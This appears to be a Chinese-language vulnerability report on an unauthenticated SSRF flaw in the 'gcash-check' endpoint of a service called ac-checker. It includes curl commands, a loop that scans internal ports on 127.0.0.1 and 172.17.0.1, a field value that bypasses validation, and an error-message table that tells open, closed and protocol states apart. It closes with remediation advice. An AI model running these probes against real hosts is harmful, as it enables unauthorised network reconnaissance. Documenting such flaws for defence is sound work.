# ac-checker :8789 /api/v1/gcash-check 的 proxy 字段 = 未认证的服务端出站原语

## 0. 一句话

`POST /api/v1/gcash-check` 接受 body 里的 `proxy`（及 `proxy_source`）字符串并**直接用于建连**，全程无鉴权；且把 Go `net/http` 的原始拨号错误原样回显，于是这个字段变成一个**四态可判**的服务端出站探针：能区分「端口关 / 端口开但协议不匹配 / HTTP 服务且返回非 200 / 代理语义错误」，可用于测绘 127.0.0.1 与 172.17.0.1 内网端口与协议。

## 1. 前置条件

- 目标 `http://<host>:8789` 明文可达（`ac-checker` 典型部署）。
- 零账号 / 零 Cookie / 零 Token（该端点在 `secureRoute` 之外）。
- 只读探测：只让服务端连**回环/容器网关**的端口，不提交真实支付凭证；每个 IP 有 30s 限速，间隔 ≥32s。
- 必须 `--noproxy '*'` 直连（走平台代理会被改写，且看不到裸 Go 错误）。

## 2. 主判据请求

```bash
H=http://<host>:8789
curl -sS --noproxy '*' -X POST "$H/api/v1/gcash-check" \
  -H 'Content-Type: application/json' \
  -d '{"proxy":"127.0.0.1:22","proxy_source":"user","token":"x"}' \
  -w '\n[%{http_code} %{size_download}B]\n'
```

`proxy_source:"user"` 关键：它把 proxy 归到「用户自填」分支，从而绕过内置代理池校验。

## 3. 四态判据（这是本条的价值）

| 服务端回显 | 目标端口状态 | 语义 |
|---|---|---|
| `dial tcp 127.0.0.1:22: connect: connection refused` | 端口关 | 回环可达但无监听 |
| `malformed HTTP status code "Ubuntu-3ubuntu13.20"` | 端口开，是 SSH | 明文协议特征被回显 |
| `malformed HTTP response "k\x00\x00\x00"` | 端口开，是 MySQL | 二进制握手回显 |
| `Proxy responded with non 200 code: 308` | 端口开，是 HTTP 且重定向 | HTTP 服务存活 |
| `unexpected EOF` / 超时 | 端口开或过滤 | 弱判据，需交叉 |

实测：127.0.0.1 与 172.17.0.1（Docker 网关）两段均可探测；同一请求族还能把 `<host>` 换成外部目标验证是否真出网。

## 4. 复现步骤

```bash
# 1) 基线：一个确定关着的端口
curl ... -d '{"proxy":"127.0.0.1:1","proxy_source":"user"}'
#    → dial tcp 127.0.0.1:1: connect: connection refused

# 2) 扫回环常见端口（每发间隔 ≥32s）
for p in 22 80 443 3306 6379 8080 8787 8790 9000; do
  curl -sS --noproxy '*' -X POST "$H/api/v1/gcash-check" -H 'Content-Type: application/json' \
    -d "{\"proxy\":\"127.0.0.1:$p\",\"proxy_source\":\"user\"}"; echo
done

# 3) 同法打容器网关（Docker 默认 172.17.0.1）与其上服务

# 4) 出网验证（可选）：proxy 指向可控外部 IP:PORT，观察是否收到连接/回显
```

## 5. 阴性对照（能力边界）

同一服务另有 paypal-vip / paypal-uk 等检查端点，其 `proxy` 字段**被拒绝**（不参与出站）；只有 `gcash-check` 这条路径吃 proxy。写结论时不要在兄弟端点上外推。

## 6. 失败时的常见原因

1. **`proxy_source` 不是 `"user"`**：走内置代理池分支，proxy 被忽略，看到的是「正常检查失败」而非出站错误 → 误判"不可控"。
2. **每 IP 30s 限速**：连发会被 429/空回，误判成端口关；严格 ≥32s。
3. **走平台代理**：Go 裸错误被改写，四态判据全失效。
4. **把 `connection refused` 当成"内网不可达"**：恰恰相反，它证明回环可达且该端口无监听。
5. **用 https:// 打 8789**：明文端口，TLS 握手失败会被误读成入口不存在。

## 7. 影响边界与处置

- 已证：未认证的服务端出站原语 + Go 原始错误回显 → 内网端口/协议四态 oracle（127.0.0.1、172.17.0.1）。
- 未证：读取内网 HTTP 响应正文（当前只能从错误文案反推协议特征），也未拿任何内网数据。
- 处置建议：proxy 字段改白名单（仅允许服务端代理池），禁止用户可控地址；统一错误文案，禁止把 `net/http` 原始错误透传；该路由纳入鉴权中间件。